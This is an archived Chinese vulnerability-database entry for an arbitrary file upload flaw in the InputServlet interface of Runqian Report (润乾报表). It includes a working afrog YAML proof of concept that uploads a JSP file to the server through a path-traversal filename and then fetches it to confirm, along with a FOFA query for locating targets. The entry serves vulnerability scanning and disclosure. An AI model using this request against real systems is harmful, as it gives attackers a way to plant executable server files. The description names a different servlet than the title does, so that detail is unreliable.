---
title: 'runqian-inputservlet-fileupload: 润乾报表前台InputServlet接口任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 润乾报表
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/runqian-inputservlet-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/bqx6z_2gUrkAWaq7Q_cuSxRT6mEiyCdCGUWUOAy7wbHAsJlAOutzO5U-vzyPNY_WPnBHrFt8Axs-6fPAy39QVNjH6jhA2Pf7J98PDRK7IhvMUIntz_RzuBkdafX94aDcV456mrMhPyLtxLHHZMZuuhNDBA
references:
- https://github.com/adminlove520/pocWiki/blob/main/%E6%B6%A6%E4%B9%BE%E6%8A%A5%E8%A1%A8InputServlet%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-6755.html
- https://cn-sec.com/archives/2647726.html
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B6%A6%E4%B9%BE%E6%8A%A5%E8%A1%A8/%E6%B6%A6%E4%B9%BE%E6%8A%A5%E8%A1%A8InputServlet%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://gitee.com/hxyue/POC1/blob/main/%E6%B6%A6%E4%B9%BE%E6%8A%A5%E8%A1%A8InputServlet%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3034790.html
- https://c.raqsoft.com.cn/article/1723511203672?p=1&m=0
---

# runqian-inputservlet-fileupload: 润乾报表前台InputServlet接口任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bqx6z_2gUrkAWaq7Q_cuSxRT6mEiyCdCGUWUOAy7wbHAsJlAOutzO5U-vzyPNY_WPnBHrFt8Axs-6fPAy39QVNjH6jhA2Pf7J98PDRK7IhvMUIntz_RzuBkdafX94aDcV456mrMhPyLtxLHHZMZuuhNDBA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：润乾报表
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

润乾报表是一个纯JAVA的企业级报表工具，支持对J2EE系统的嵌入式部署，无缝集成。润乾报表dataSphereServlet接口存在任意文件上传漏洞。fofa：body="润乾报表" || body="/raqsoft"

## PoC

```yaml
id: runqian-inputservlet-fileupload
info:
  name: 润乾报表前台InputServlet接口任意文件上传漏洞
  author: avic123
  severity: critical
  verified: true
  description: |
    润乾报表是一个纯JAVA的企业级报表工具，支持对J2EE系统的嵌入式部署，无缝集成。润乾报表dataSphereServlet接口存在任意文件上传漏洞。
    fofa：body="润乾报表" || body="/raqsoft"
  reference:
    - https://blog.csdn.net/weixin_48539059/article/details/140660326
  tags: runqian,fileupload
  created: 2025/01/23

set:
  randstr: randomLowercase(8)
  rand1: randomInt(1, 100)
rules:
  r0:
    request:
      method: POST
      path: /InputServlet?action=12
      headers:
        Content-Type: multipart/form-data; boundary=00content0boundary00
        Accept: text/html, image/gif, image/jpeg, *; q=.2, */*; q=.2
      body: |

        --00content0boundary00
        Content-Disposition: form-data; name="upsize"

        1024
        --00content0boundary00
        Content-Disposition: form-data; name="file"; filename="/\..\\..\\..\{{rand1}}.jsp"
        Content-Type: image/jpeg

        <%out.println("{{randstr}}");%>
        --00content0boundary00--
    expression: response.status == 200 && response.body.bcontains(b'_uploadFileSuccess')
  r1:
    request:
      method: GET
      path: /{{rand1}}.jsp
    expression: response.status == 200 && response.body.bcontains(bytes(randstr))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_runqian-inputservlet-fileupload-润乾报表前台inputservlet接口任意文件上传漏洞.yaml`](../../pocs/2025/2025_runqian-inputservlet-fileupload-润乾报表前台inputservlet接口任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/runqian-inputservlet-fileupload.yaml
- https://github.com/adminlove520/pocWiki/blob/main/%E6%B6%A6%E4%B9%BE%E6%8A%A5%E8%A1%A8InputServlet%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-6755.html
- https://cn-sec.com/archives/2647726.html
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B6%A6%E4%B9%BE%E6%8A%A5%E8%A1%A8/%E6%B6%A6%E4%B9%BE%E6%8A%A5%E8%A1%A8InputServlet%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://gitee.com/hxyue/POC1/blob/main/%E6%B6%A6%E4%B9%BE%E6%8A%A5%E8%A1%A8InputServlet%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3034790.html
- https://c.raqsoft.com.cn/article/1723511203672?p=1&m=0
